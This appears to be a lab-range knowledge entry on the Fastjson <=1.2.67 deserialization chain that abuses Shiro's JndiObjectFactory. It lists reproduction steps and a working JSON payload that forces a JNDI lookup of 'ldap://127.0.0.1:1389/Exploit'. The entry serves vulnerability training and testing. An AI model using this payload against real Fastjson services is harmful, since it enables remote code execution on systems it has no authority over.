---
id: v167-shiro-jndi
title: Shiro JndiObjectFactory (<=1.2.67)
category: FastJSON 1.2.60~1.2.67 Specific Chains
navLabel: 1.2.67 Shiro JNDI
navOrder: 14
learnOrder: 22
difficulty: Beginner
affected: Original scenario
scenario: v167-shiro-jndi
businessEndpoint: /api/parse
businessField: prefs
summary: "Corresponds to Fastjson <=1.2.67 in the documentation. Requires the shiro-core dependency with AutoType enabled."
source: 1.0.0
versions: 1.2.67
---

# Shiro JndiObjectFactory (<=1.2.67)

## Overview
Corresponds to Fastjson <=1.2.67 in the documentation. Requires the shiro-core dependency with AutoType enabled.

## Scenario information
- Version: <=1.2.67
- Dependency: shiro-core
- Method: JNDI

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in Expert Mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (Original scenario)
```json
{
  "@type": "org.apache.shiro.jndi.JndiObjectFactory",
  "resourceName": "ldap://127.0.0.1:1389/Exploit",
  "instance": {
    "$ref": "$.instance"
  }
}
```

## Notes
This entry was fully imported from the 1.0.0 original project scenario "Shiro JndiObjectFactory (<=1.2.67)" to keep the knowledge entry complete; detailed chain-level tracking may be expanded in later versions.

## Source
- FastJSON Range 1.0.0 scenario: `v167-shiro-jndi`
- Default endpoint: `/api/parse`
